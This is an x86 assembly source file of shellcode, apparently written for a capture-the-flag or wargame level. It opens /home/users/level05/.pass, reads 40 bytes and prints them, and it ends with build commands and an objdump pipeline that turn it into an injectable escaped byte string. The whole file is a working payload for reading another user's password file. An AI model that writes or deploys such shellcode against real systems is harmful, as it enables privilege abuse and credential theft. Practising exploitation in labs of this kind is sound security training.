.section .text
.global _start

# https://syscalls.mebeim.net/?table=x86/32/ia32/latest
# https://syscalls32.paolostivanin.com/
# https://github.com/torvalds/linux/blob/master/arch/x86/entry/syscalls/syscall_32.tbl
# Arguments (ebx, ecx, edx, esi, edi, ebp)

_start:
  # open("/home/users/level05/.pass", 0)
  xor     %eax, %eax           # Clear %eax
  pushl   %eax                 # Push NULL (terminator for the string)
  pushl $0x73736170
  pushl $0x2e2f3530
  pushl $0x6c657665
  pushl $0x6c2f7372
  pushl $0x6573752f
  pushl $0x656d6f68
  pushl $0x2f2f2f2f
  mov   %esp, %ebx
  xor   %ecx, %ecx
  xor   %edx, %edx
  mov   $0x5, %al # Syscall number for open (5)
  int   $0x80     # Trigger the syscall (open)

  # read(esp, buffer, 40)
  mov   %eax, %ebx # fd
  mov   %esp, %ecx # buffer
  xor   %edx, %edx
  mov   $0x28, %dl # 40 char
  mov   $0x3, %al  # Syscall number for read (3)
  int   $0x80      # Trigger the syscall (read)

  # write(1, esp, 40)
  xor   %ebx, %ebx
  mov   $0x1,  %bl
  mov   %esp,  %ecx
  xor   %edx, %edx
  mov   $0x28, %dl
  mov   $0x4, %al  # Syscall number for write (4)
  int   $0x80      # Trigger the syscall (write)

  # exit(0)
  xor %ebx, %ebx
  mov $0x1, %al
  int $0x80


# 00000000  2f 68 6f 6d 65 2f 75 73  65 72 73 2f 6c 65 76 65  |/home/users/leve|
# 00000010  6c 30 35 2f 2e 70 61 73  73                       |l05/.pass|

# 00000000  73 73 61 70 2e 2f 35 30  6c 65 76 65 6c 2f 73 72  |ssap./50level/sr|
# 00000010  6573752f 656d6f68  2f                       |esu/emoh/|

# as --32 -o read_password.o read_password.asm
# ld -m elf_i386 -o read_password read_password.o
# objdump -d read_password.o | grep -oP '^\s+\S+:\s+(\S{2} )+' | grep -oP '(\S{2} )+' | awk '{for(i=1; i<=NF;i++) printf "\\x%s", $i}'
